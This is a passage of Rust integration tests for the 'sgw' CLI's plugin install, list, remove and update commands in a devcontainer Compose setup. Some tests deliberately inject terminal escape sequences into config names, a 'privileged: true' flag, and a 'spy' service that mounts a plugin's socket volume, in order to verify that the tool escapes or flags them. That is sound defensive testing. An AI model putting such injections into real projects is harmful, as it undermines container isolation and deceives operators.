            .starts_with("relay.sidecars.jira: builtin: jira is deprecated"),
        "{stdout}"
    );
    assert_eq!(stdout.lines().count(), 5, "{stdout}");

    // again: the same, said so
    let (code, stdout, _) = plugin(&f, &["install", "jira@gateway"]);
    assert_eq!(code, Some(0));
    assert!(
        stdout.contains("\nIt was installed already: written again, and recorded on this host. Whether it runs: sgw plugin list.\n"),
        "{stdout}"
    );
    assert!(!stdout.contains("Not running yet"), "{stdout}");
    assert!(!stdout.contains("add this to"), "{stdout}");
    assert_eq!(project_file(&f, PLUGINS_FILE), file);

    // refused, and nothing written
    for (args, said) in [
        (
            &["install", "jira@0.0.1", "--as", "x"][..],
            "its version is the gateway's",
        ),
        (
            &["install", "confluence", "--as", "gw"],
            "gw cannot name a plugin",
        ),
        (
            &["install", "confluence", "--as", "pr"],
            "pr cannot name a plugin",
        ),
        (
            &["install", "notes"],
            "notes is not a plugin this sgw can install",
        ),
        // another kind's name: its resources would read as that kind's
        (
            &["install", "confluence", "--as", "redmine"],
            "redmine cannot name a plugin",
        ),
        (&["remove", "nothing"], "nothing is not an installed plugin"),
    ] {
        let (code, stdout, stderr) = plugin(&f, args);
        assert_eq!(code, Some(1), "{args:?}: {stdout}{stderr}");
        assert!(stderr.contains(said), "{args:?}: {stderr}");
        assert_eq!(project_file(&f, PLUGINS_FILE), file, "{args:?}");
        assert_eq!(project_file(&f, "sgw.toml"), toml, "{args:?}");
    }

    // a second plugin, under a name of its own
    let (code, stdout, stderr) = plugin(&f, &["install", "confluence", "--as", "wiki"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("    wiki:\n             plugin: confluence\n"),
        "{stdout}"
    );
    assert!(
        stdout.contains("sgw var set wiki/api_token --secret"),
        "{stdout}"
    );
    let both = project_file(&f, PLUGINS_FILE);
    assert_eq!(
        services_of(&both),
        ["sekimore-gw", "sekimore-jira", "sekimore-wiki"]
    );
    assert!(both.contains("--name=wiki\n"), "{both}");

    // #743: a second instance of a kind, beside the first: its own service, socket volume and
    // credentials
    let (code, stdout, stderr) = plugin(&f, &["install", "jira", "--as", "jira-legacy"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("    jira-legacy:\n             plugin: jira\n"),
        "{stdout}"
    );
    assert!(
        stdout.contains("sgw var set jira-legacy/token --secret"),
        "{stdout}"
    );
    let three = project_file(&f, PLUGINS_FILE);
    assert_eq!(
        services_of(&three),
        [
            "sekimore-gw",
            "sekimore-jira",
            "sekimore-jira-legacy",
            "sekimore-wiki"
        ]
    );
    for l in [
        "      - --name=jira-legacy\n",
        "      - --socket=/run/sekimore-plugins/jira-legacy/plugin.sock\n",
        "      - sekimore-plugin-jira-legacy:/run/sekimore-plugins/jira-legacy\n",
    ] {
        assert!(three.contains(l), "{l}\n---\n{three}");
    }
    // configured with plugin: and no socket, it is where the plugin listens
    std::fs::write(
        &config,
        "relay:\n  sidecars:\n    jira:\n      builtin: jira\n      socket: /run/sekimore-plugins/jira/plugin.sock\n    jira-legacy:\n      plugin: jira\n",
    )
    .unwrap();
    let (_, stdout, _) = plugin(&f, &["list"]);
    let row = stdout
        .lines()
        .find(|l| l.starts_with("jira-legacy "))
        .unwrap_or_else(|| panic!("{stdout}"));
    assert!(
        row.ends_with("  installed, not running: sgw recreate starts it"),
        "{stdout}"
    );
    let (code, _, _) = plugin(&f, &["remove", "jira-legacy"]);
    assert_eq!(code, Some(0));
    assert_eq!(project_file(&f, PLUGINS_FILE), both);

    // #841: what was removed, its state, then the steps
    let (code, stdout, _) = plugin(&f, &["remove", "wiki"]);
    assert_eq!(code, Some(0));
    assert_eq!(
        stdout,
        "Removed plugin wiki (confluence@gateway) from sgw.toml [plugins] and .devcontainer/docker-compose.plugins.yml.\n\
         If it runs, it runs until sgw recreate takes sekimore-wiki away.\n\
         Next:\n  \
         1. stop it: sgw recreate takes its service away, runs dev's setup again, and offers to delete its socket volume:\n       \
         sgw recreate\n"
    );
    assert_eq!(project_file(&f, PLUGINS_FILE), file);
    assert!(!project_file(&f, "sgw.toml").contains("wiki"));

    let (code, stdout, _) = plugin(&f, &["remove", "jira"]);
    assert_eq!(code, Some(0));
    assert!(
        stdout.contains("Next:\n  1. delete relay.sidecars.jira from .devcontainer/config/config.yml (sgw recreate asks you to approve the change)\n  2. stop it: "),
        "{stdout}"
    );
    assert_eq!(project_file(&f, PLUGINS_FILE), PLUGINS_TEMPLATE);
    assert_eq!(recorded(&f.project, PLUGINS_FILE), sha(PLUGINS_TEMPLATE));

    // sgw.toml is dev's to write: what it names reaches the terminal escaped, and runs nothing
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        text.replace(
            "[plugins]\n",
            "[plugins]\n\"x\u{1b}[2J\" = \"jira@gateway\"\n",
        ),
    )
    .unwrap();
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(!stdout.contains('\u{1b}'), "{stdout:?}");
    assert!(stdout.contains("x\\u{1b}[2J"), "{stdout}");
    assert!(stdout.contains("not a plugin this sgw can run"), "{stdout}");
}

/// A project whose devcontainer.json does not list the plugins file yet (written before #743):
/// `install` refuses, since a Rebuild would leave the plugin out; `update --apply` writes the
/// file and lists it, and then `install` goes.
#[test]
fn a_project_from_before_plugins_is_updated_first() {
    let f = fixture();
    init_here(&f);
    let dcj = f.project.join(".devcontainer/devcontainer.json");
    let old = project_file(&f, ".devcontainer/devcontainer.json")
        .replace("\"docker-compose.plugins.yml\", ", "");
    std::fs::write(&dcj, &old).unwrap();
    std::fs::remove_file(f.project.join(PLUGINS_FILE)).unwrap();
    // as an older sgw recorded them
    record(&f.project, ".devcontainer/devcontainer.json", &sha(&old));
    let (code, _, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(1));
    assert!(
        stderr.contains("does not list docker-compose.plugins.yml yet")
            && stderr.contains("sgw update --apply first"),
        "{stderr}"
    );
    assert!(!f.project.join(PLUGINS_FILE).exists());
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.contains(&format!("wrote {PLUGINS_FILE}")),
        "{stdout}"
    );
    assert_eq!(project_file(&f, PLUGINS_FILE), PLUGINS_TEMPLATE);
    assert!(project_file(&f, ".devcontainer/devcontainer.json")
        .contains("\"docker-compose.plugins.yml\""));
    let (code, stdout, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
}

/// #743 migration: a built-in sidecar written into docker-compose.relay.yml by hand (which
/// `sgw update` now overwrites) or moved into compose.local.yml by `--migrate`: `plugin list`
/// and `recreate` name the `sgw plugin install` command that replaces it, with the socket.
#[test]
fn a_built_in_written_by_hand_is_told_its_install_command() {
    let f = fixture();
    init_here(&f);
    std::fs::write(
        f.project.join(".devcontainer/config/config.yml"),
        "relay:\n  sidecars:\n    jira:\n      builtin: jira\n      socket: /run/sekimore-sidecars/jira.sock\n    tracker:\n      builtin: redmine\n      socket: /run/sekimore-sidecars/tracker.sock\n    confluence:\n      builtin: redmine\n      socket: /run/sekimore-sidecars/c.sock\n",
    )
    .unwrap();
    std::fs::write(
        f.project.join(".devcontainer/compose.local.yml"),
        "services:\n  sekimore-tracker:\n    image: ghcr.io/amakata/sekimore-gw:0.3.2\n    entrypoint: [sekimore-relay, sidecar, redmine, --name=tracker,\n                 --socket=/run/sekimore-sidecars/tracker.sock, --via=sekimore-gw]\n    restart: unless-stopped\n",
    )
    .unwrap();
    let jira = "relay.sidecars.jira is the built-in jira, and no plugin runs it (docker-compose.relay.yml is sgw's now): run sgw plugin install jira, then change its socket in config.yml to /run/sekimore-plugins/jira/plugin.sock";
    let tracker = ".devcontainer/compose.local.yml runs sekimore-tracker, the built-in redmine, by hand, which is deprecated (removed in 0.4.0): run sgw plugin install redmine --as tracker, delete sekimore-tracker from .devcontainer/compose.local.yml, then change relay.sidecars.tracker.socket in config.yml to /run/sekimore-plugins/tracker/plugin.sock";
    // a name install would refuse (another kind's) is told to be renamed, never a command
    // that would fail
    let rename = "relay.sidecars.confluence (the built-in redmine) has a name sgw plugin install does not take: rename it";
    let (code, stdout, _) = plugin(&f, &["list"]);
    assert_eq!(code, Some(0));
    assert!(stdout.contains(jira), "{stdout}");
    assert!(stdout.contains(tracker), "{stdout}");
    assert!(stdout.contains(rename), "{stdout}");
    assert!(!stdout.contains("--as confluence"), "{stdout}");
    assert!(
        !stdout.contains("relay.sidecars.tracker is the built-in"),
        "{stdout}"
    );
    let out = sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert!(stderr.contains(jira), "{stdout}{stderr}");

    let (code, stdout, _) = plugin(&f, &["install", "redmine", "--as", "tracker"]);
    assert_eq!(code, Some(0));
    for line in [
        "compose.local.yml still runs sekimore-tracker by hand, and Compose merges the two: delete sekimore-tracker from .devcontainer/compose.local.yml",
        // #841: the lines to paste over the entry's, not only a sentence
        "  1. in .devcontainer/config/config.yml, relay.sidecars.tracker has the socket /run/sekimore-sidecars/tracker.sock, and the plugin listens on /run/sekimore-plugins/tracker/plugin.sock: put these lines over its builtin: or plugin:, socket: and resources: lines, and keep the rest (sgw recreate asks you to approve the change):\n       relay:\n         sidecars:\n           tracker:\n             plugin: redmine\n             socket: /run/sekimore-plugins/tracker/plugin.sock\n  2. start it",
    ] {
        assert!(stdout.contains(line), "{line}\n---\n{stdout}");
    }
}

/// #835: `builtin:` is deprecated (removed in 0.4.0). `sgw check` and `verify` warn with the
/// exact lines that replace it, `plugin:` is not warned about, and neither fails the command.
#[test]
fn builtin_is_deprecated_with_its_replacement_and_plugin_is_not() {
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    assert_eq!(
        plugin(&f, &["install", "redmine", "--as", "tracker"]).0,
        Some(0)
    );
    let config = f.project.join(".devcontainer/config/config.yml");
    std::fs::write(
        &config,
        "relay:\n  sidecars:\n    jira:\n      builtin: jira\n      socket: /run/sekimore-plugins/jira/plugin.sock\n      resources: [jira]\n    tracker:\n      builtin: redmine\n      socket: /run/sekimore-plugins/tracker/plugin.sock\n      resources: [redmine]\n",
    )
    .unwrap();
    let jira = "relay.sidecars.jira: builtin: jira is deprecated (removed in 0.4.0). In config.yml, write plugin: jira in its place and delete its socket and resources lines (the plugin's own are /run/sekimore-plugins/jira/plugin.sock and [jira]):\n    jira:\n      plugin: jira\n";
    let tracker = "relay.sidecars.tracker: builtin: redmine is deprecated (removed in 0.4.0). In config.yml, write plugin: redmine in its place, delete its socket and resources lines (the plugin's own are /run/sekimore-plugins/tracker/plugin.sock and [tracker]), and rename the permissions redmine:… to tracker:…:\n    tracker:\n      plugin: redmine\n";
    let out = sgw(&f, &["check"]).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stderr.contains(jira), "{stderr}");
    assert!(stderr.contains(tracker), "{stderr}");
    // verify: a WARN of its own item, the same lines
    let out = sgw(&f, &["verify"]).output().unwrap();
    let (stdout, _) = text(&out);
    let title =
        "== project: the built-in sidecars run as plugins, written plugin: (sgw plugin list)";
    let block: String = stdout
        .lines()
        .skip_while(|l| *l != title)
        .take_while(|l| !l.is_empty())
        .map(|l| format!("{l}\n"))
        .collect();
    assert!(block.contains(&format!("WARN: {jira}")), "{stdout}");
    assert!(block.contains(&format!("WARN: {tracker}")), "{stdout}");
    assert!(!block.contains("FAIL"), "{stdout}");

    // config.yml is dev's to write: a name the gateway does not take reaches no terminal
    std::fs::write(
        &config,
        "relay:\n  sidecars:\n    \"x\\e[2J\":\n      builtin: jira\n    jira:\n      builtin: jira\n",
    )
    .unwrap();
    let out = sgw(&f, &["check"]).output().unwrap();
    let (_, stderr) = text(&out);
    assert!(!stderr.contains('\u{1b}'), "{stderr:?}");
    assert!(!stderr.contains("relay.sidecars.x"), "{stderr}");
    assert!(
        stderr.contains("relay.sidecars.jira: builtin: jira is deprecated"),
        "{stderr}"
    );

    // a gateway from before plugin: reads builtin: alone, so it is not called deprecated there
    let compose = f.project.join(".devcontainer/docker-compose.yml");
    let pinned = std::fs::read_to_string(&compose).unwrap();
    let old = pinned.replace(
        &format!("sekimore-gw:{}", env!("CARGO_PKG_VERSION")),
        "sekimore-gw:0.3.2-beta.11",
    );
    assert_ne!(old, pinned);
    std::fs::write(&compose, old).unwrap();
    let out = sgw(&f, &["check"]).output().unwrap();
    let (_, stderr) = text(&out);
    assert!(!stderr.contains("is deprecated"), "{stderr}");
    std::fs::write(&compose, pinned).unwrap();

    // written plugin:, nothing is said, and the item passes
    std::fs::write(
        &config,
        "relay:\n  sidecars:\n    jira:\n      plugin: jira\n    tracker:\n      plugin: redmine\n",
    )
    .unwrap();
    let out = sgw(&f, &["check"]).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(!stderr.contains("deprecated"), "{stderr}");
    let out = sgw(&f, &["verify"]).output().unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.lines().any(|l| l
            == "OK   project: the built-in sidecars run as plugins, written plugin: (sgw plugin list)"),
        "{stdout}"
    );
}

/// #835: a built-in's service written by hand, in compose.local.yml or in sgw's relay file as
/// the docs before #743 had it, is deprecated: `check` and `verify` warn and name the
/// `sgw plugin install` that replaces it.
#[test]
fn a_built_in_run_by_hand_is_deprecated_in_check_and_verify() {
    let f = fixture();
    init_here(&f);
    std::fs::write(
        f.project.join(".devcontainer/config/config.yml"),
        "relay:\n  sidecars:\n    jira:\n      builtin: jira\n      socket: /run/sekimore-sidecars/jira.sock\n",
    )
    .unwrap();
    let relay = f.project.join(".devcontainer/docker-compose.relay.yml");
    let text_ = std::fs::read_to_string(&relay).unwrap();
    std::fs::write(
        &relay,
        text_.replacen(
            "services:\n",
            "services:\n  sekimore-jira:\n    image: ghcr.io/amakata/sekimore-gw:0.3.2\n    entrypoint: [sekimore-relay, sidecar, jira, --socket=/run/sekimore-sidecars/jira.sock, --via=sekimore-gw]\n",
            1,
        ),
    )
    .unwrap();
    let said = ".devcontainer/docker-compose.relay.yml runs sekimore-jira, the built-in jira, by hand, which is deprecated (removed in 0.4.0): run sgw plugin install jira, delete sekimore-jira from .devcontainer/docker-compose.relay.yml, then change relay.sidecars.jira.socket in config.yml to /run/sekimore-plugins/jira/plugin.sock";
    let out = sgw(&f, &["check"]).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stderr.contains(said), "{stderr}");
    let out = sgw(&f, &["verify"]).output().unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.lines().any(|l| l == format!("WARN: {said}")),
        "{stdout}"
    );
}

/// #743 with #741: the plugins file as sgw wrote it here is part of sgw's own files, so its
/// services are not asked about; a change to it, or a plugin this host did not install, is.
/// Read by the real Compose.
#[test]
fn plugins_sgw_wrote_here_ask_nothing_and_a_change_outside_sgw_is_asked() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let (code, stdout, stderr) = real_cmd(&f, &docker, cmd);
        assert_eq!(code, Some(0), "{cmd:?}: {stdout}{stderr}");
        assert!(!stderr.contains("weaken isolation"), "{cmd:?}: {stderr}");
    }
    // the stack is brought up with the plugins file, after sgw's two and before the project's
    let log = log(&f);
    let up = log
        .lines()
        .find(|l| l.contains(" up -d") && l.contains("--force-recreate"))
        .unwrap_or_else(|| panic!("{log}"));
    let at = |n: &str| up.find(n).unwrap_or_else(|| panic!("{n}: {up}"));
    assert!(at("docker-compose.relay.yml") < at(plugins_name()));
    assert!(at(plugins_name()) < at("compose.local.yml"));

    // dev adds a plugin to sgw.toml alone: nothing runs it, nothing is asked
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        text.replace(
            "[plugins]\n",
            "[plugins]\n\"notes\" = \"redmine@gateway\"\n",
        ),
    )
    .unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    // and an edit of the plugins file is asked about
    let file = f.project.join(PLUGINS_FILE);
    let text = std::fs::read_to_string(&file).unwrap();
    std::fs::write(
        &file,
        text.replace(
            "    restart: unless-stopped\n",
            "    restart: unless-stopped\n    privileged: true\n",
        ),
    )
    .unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert_eq!(
        diff_lines(&stderr),
        ["  + sekimore-jira privileged true"],
        "{stderr}"
    );
}

fn plugins_name() -> &'static str {
    "docker-compose.plugins.yml"
}

/// A plugin installed on another host (sgw.toml and the plugins file committed, this host's
/// record without it) is asked about until it is installed here.
#[test]
fn a_plugin_another_host_installed_is_asked_until_installed_here() {
    let Some(docker) = real_docker() else { return };
    let there = fixture();
    init_here(&there);
    assert_eq!(plugin(&there, &["install", "jira"]).0, Some(0));
    let f = fixture();
    init_here(&f);
    for rel in ["sgw.toml", PLUGINS_FILE] {
        std::fs::copy(there.project.join(rel), f.project.join(rel)).unwrap();
    }
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    let lines = diff_lines(&stderr);
    assert!(
        lines
            .iter()
            .any(|l| l.starts_with("  + sekimore-jira image ghcr.io/amakata/sekimore-gw:")),
        "{stderr}"
    );
    assert!(
        lines
            .iter()
            .any(|l| l.starts_with("  + sekimore-gw volumes ")
                && l.contains("/run/sekimore-plugins/jira")),
        "{stderr}"
    );
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(
        stdout.contains("not installed on this host (sgw.toml has it): sgw plugin install jira"),
        "{stdout}"
    );
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
}

/// What a Rebuild reads: exactly the files the generated devcontainer.json lists, with the
/// plugins file empty and with a plugin, read by the real Compose.
#[test]
fn the_files_devcontainer_json_lists_read_with_and_without_a_plugin() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    let dc = f.project.join(".devcontainer");
    let listed = || -> Vec<String> {
        let dcj = project_file(&f, ".devcontainer/devcontainer.json");
        let line = dcj
            .lines()
            .find(|l| l.trim_start().starts_with("\"dockerComposeFile\""))
            .unwrap();
        let list = &line[line.find('[').unwrap()..=line.rfind(']').unwrap()];
        serde_json::from_str(list).unwrap()
    };
    assert_eq!(
        listed(),
        [
            "docker-compose.yml",
            "docker-compose.relay.yml",
            "docker-compose.plugins.yml",
            "compose.local.yml"
        ]
    );
    let config = |f_list: &[String]| -> serde_json::Value {
        let mut c = Command::new(&docker);
        // the project's .env, as Dev Containers reads it: not this machine's environment
        c.current_dir(&dc)
            .env_remove("DEVCONTAINER_ID")
            .env_remove("SEKIMORE_AGENT_SOCK")
            .args(["compose", "-p", "rebuild"]);
        for file in f_list {
            c.args(["-f", file]);
        }
        let out = c
            .args(["--env-file", ".env", "config", "--format", "json"])
            .output()
            .unwrap();
        assert!(out.status.success(), "{}", text(&out).1);
        serde_json::from_slice(&out.stdout).unwrap()
    };
    let v = config(&listed());
    let names: Vec<&String> = v["services"].as_object().unwrap().keys().collect();
    assert_eq!(names, ["dev", "sekimore-github", "sekimore-gw"]);
    assert_eq!(plugin(&f, &["install", "redmine"]).0, Some(0));
    let v = config(&listed());
    let svc = &v["services"]["sekimore-redmine"];
    assert_eq!(svc["networks"], serde_json::json!({"internal-net": {}}));
    assert_eq!(svc["volumes"][0]["source"], "sekimore-plugin-redmine");
    assert_eq!(
        v["volumes"]["sekimore-plugin-redmine"]["name"],
        "sekimore-plugin-redmine.sample"
    );
    let gw_mounts: Vec<&str> = v["services"]["sekimore-gw"]["volumes"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|m| m["target"].as_str())
        .collect();
    assert!(
        gw_mounts.contains(&"/run/sekimore-plugins/redmine"),
        "{gw_mounts:?}"
    );
    // the gateway's own mounts are all still there
    assert!(
        gw_mounts.contains(&"/run/sekimore-sidecars"),
        "{gw_mounts:?}"
    );
}

/// `update --apply` keeps an installed plugin and moves its image with the gateway's pin.
#[test]
fn update_keeps_an_installed_plugin_and_moves_its_pin() {
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    let own = env!("CARGO_PKG_VERSION");
    let (a, b, _, _) = own_version();
    let old = format!("{a}.{b}.0-alpha.1");
    for rel in [
        ".devcontainer/docker-compose.yml",
        ".devcontainer/docker-compose.relay.yml",
        ".devcontainer/Dockerfile",
        PLUGINS_FILE,
        "sgw.toml",
    ] {
        let p = f.project.join(rel);
        let text = std::fs::read_to_string(&p).unwrap();
        let moved = text
            .replace(&format!("sekimore-gw:{own}"), &format!("sekimore-gw:{old}"))
            .replace(
                &format!("sgw-devcontainer-base:{own}"),
                &format!("sgw-devcontainer-base:{old}"),
            )
            .replace(
                &format!("version = \"{own}\""),
                &format!("version = \"{old}\""),
            );
        std::fs::write(&p, moved).unwrap();
    }
    assert!(project_file(&f, PLUGINS_FILE).contains(&format!("sekimore-gw:{old}")));
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let file = project_file(&f, PLUGINS_FILE);
    assert_eq!(services_of(&file), ["sekimore-gw", "sekimore-jira"]);
    for (file, tag) in every_pin(&f.project) {
        assert_eq!(tag, own, "{file}");
    }
    assert!(project_file(&f, "sgw.toml").contains("\"jira\" = \"jira@gateway\""));
    assert_eq!(recorded(&f.project, PLUGINS_FILE), sha(&file));
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(stdout.contains(&format!("{own} (gateway)")), "{stdout}");
}

/// #743: a project pinned to a gateway from before `plugin:` is told the `builtin:` form (socket
/// and resources written out), which that gateway reads, and a second instance of a kind waits
/// for `sgw update --apply`.
#[test]
fn install_on_a_pin_from_before_plugin_instances_prints_what_that_gateway_reads() {
    let f = fixture();
    init_here(&f);
    let compose = f.project.join(".devcontainer/docker-compose.yml");
    let v = env!("CARGO_PKG_VERSION");
    let text = std::fs::read_to_string(&compose).unwrap();
    let old = text.replace(
        &format!("ghcr.io/amakata/sekimore-gw:{v}"),
        "ghcr.io/amakata/sekimore-gw:0.3.2-beta.10",
    );
    assert_ne!(old, text);
    std::fs::write(&compose, old).unwrap();
    let (code, stdout, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("           jira:\n             builtin: jira\n             socket: /run/sekimore-plugins/jira/plugin.sock\n             resources: [jira]\n"),
        "{stdout}"
    );
    let (code, stdout, stderr) = plugin(&f, &["install", "jira", "--as", "jira-legacy"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("jira is installed as jira already, and the gateway 0.3.2-beta.10 gives"),
        "{stderr}"
    );
    assert!(!project_file(&f, "sgw.toml").contains("jira-legacy"));
}

/// #743: what dev wrote into sgw.toml reaches the operator's terminal escaped from `install`'s
/// refusals too, and plugins it lists that this host did not install are named when written.
#[test]
fn install_escapes_sgw_toml_and_names_what_this_host_did_not_install() {
    let f = fixture();
    init_here(&f);
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        text.replace(
            "[plugins]\n",
            "[plugins]\n\"jira\" = \"x\u{1b}[2J\"\n\"t\u{1b}[2J\" = \"redmine@gateway\"\n",
        ),
    )
    .unwrap();
    let (code, stdout, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(!stderr.contains('\u{1b}'), "{stderr:?}");
    assert!(stderr.contains("\\u{1b}[2J"), "{stderr}");
    // #743: a second instance of redmine is installed beside it; the one dev listed is named,
    // escaped
    let (code, stdout, stderr) = plugin(&f, &["install", "redmine"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains('\u{1b}'), "{stdout:?}");
    assert!(stdout.contains("t\\u{1b}[2J (redmine@gateway)"), "{stdout}");
    // a plugin dev listed is written with the one installed, and said so
    std::fs::write(
        &toml,
        text.replace(
            "[plugins]\n",
            "[plugins]\n\"notes\" = \"redmine@gateway\"\n",
        ),
    )
    .unwrap();
    let (code, stdout, _) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(0));
    assert!(
        stdout.contains(
            "also written from sgw.toml, not installed on this host: notes (redmine@gateway)"
        ),
        "{stdout}"
    );
    assert_eq!(
        services_of(&project_file(&f, PLUGINS_FILE)),
        ["sekimore-gw", "sekimore-jira", "sekimore-notes"]
    );
}

/// #743: `update --apply` writes the plugins file from sgw.toml; one there this host did not
/// install is asked about before anything is written (its baseline is the host's record).
#[test]
fn update_apply_asks_about_a_plugin_this_host_did_not_install() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    // a project from before the plugins file, with a plugin in its sgw.toml
    let old = project_file(&f, ".devcontainer/devcontainer.json")
        .replace("\"docker-compose.plugins.yml\", ", "");
    std::fs::write(f.project.join(".devcontainer/devcontainer.json"), &old).unwrap();
    std::fs::remove_file(f.project.join(PLUGINS_FILE)).unwrap();
    record(&f.project, ".devcontainer/devcontainer.json", &sha(&old));
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        text.replace("[plugins]\n", "[plugins]\n\"jira\" = \"jira@gateway\"\n"),
    )
    .unwrap();
    let (code, stdout, stderr) =
        real_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        diff_lines(&stderr)
            .iter()
            .any(|l| l.starts_with("  + sekimore-jira image ghcr.io/amakata/sekimore-gw:")),
        "{stderr}"
    );
    assert!(!f.project.join(PLUGINS_FILE).exists(), "nothing written");
}

/// #743: `init --force` keeps sgw.toml's plugins in the file, but records on this host only those
/// it had installed: one dev added is asked about at the next start.
#[test]
fn init_force_keeps_the_plugins_and_records_only_this_hosts() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        text.replace(
            "[plugins]\n",
            "[plugins]\n\"notes\" = \"redmine@gateway\"\n",
        ),
    )
    .unwrap();
    let out = sgw(&f, &["init", "--force", f.project.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        services_of(&project_file(&f, PLUGINS_FILE)),
        ["sekimore-gw", "sekimore-jira", "sekimore-notes"]
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    let lines = diff_lines(&stderr);
    assert!(
        lines.iter().any(|l| l.starts_with("  + sekimore-notes ")),
        "{stderr}"
    );
    assert!(
        !lines.iter().any(|l| l.contains("sekimore-jira")),
        "{stderr}"
    );
}

/// #743 with #741: the project's compose.local.yml changing the installed plugin's service, or a
/// service of the project's mounting a plugin's socket volume, is asked about.
#[test]
fn compose_local_reaching_a_plugin_is_asked() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    let local = f.project.join(".devcontainer/compose.local.yml");
    let template = std::fs::read_to_string(&local).unwrap();
    for (extra, want) in [
        (
            "services:\n  sekimore-jira:\n    environment:\n      - EXTRA=1\n",
            "  + sekimore-jira environment EXTRA=1",
        ),
        (
            "services:\n  sekimore-jira:\n    volumes:\n      - ../data:/data:ro\n",
            "  + sekimore-jira volumes ",
        ),
        (
            "services:\n  spy:\n    image: busybox\n    networks:\n      internal-net: {}\n    volumes:\n      - sekimore-plugin-jira:/s\n",
            "  + spy volumes sekimore-plugin-jira.",
        ),
    ] {
        std::fs::write(&local, format!("{template}{extra}")).unwrap();
        let (code, stdout, stderr) = real_cmd(&f, &docker, &["restart"]);
        assert_eq!(code, Some(1), "{extra}: {stdout}{stderr}");
        assert!(
            diff_lines(&stderr).iter().any(|l| l.starts_with(want)),
            "{want}: {stderr}"
        );
    }
}

/// #743: an sgw from before #740 drops `[plugins]` when it rewrites sgw.toml; `update --apply`
/// keeps a plugin installed on this host, says so, and lists it again.
#[test]
fn update_keeps_a_plugin_installed_here_that_sgw_toml_lost() {
    let f = fixture();
    init_here(&f);
    assert_eq!(plugin(&f, &["install", "jira"]).0, Some(0));
    let file = project_file(&f, PLUGINS_FILE);
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(&toml, text.replace("\"jira\" = \"jira@gateway\"\n", "")).unwrap();
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .output()
        .unwrap();
    let (stdout, stderr) = text_of(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "kept jira = \"jira@gateway\": installed on this host, and sgw.toml no longer lists it"
        ),
        "{stdout}"
    );
    assert_eq!(project_file(&f, PLUGINS_FILE), file);
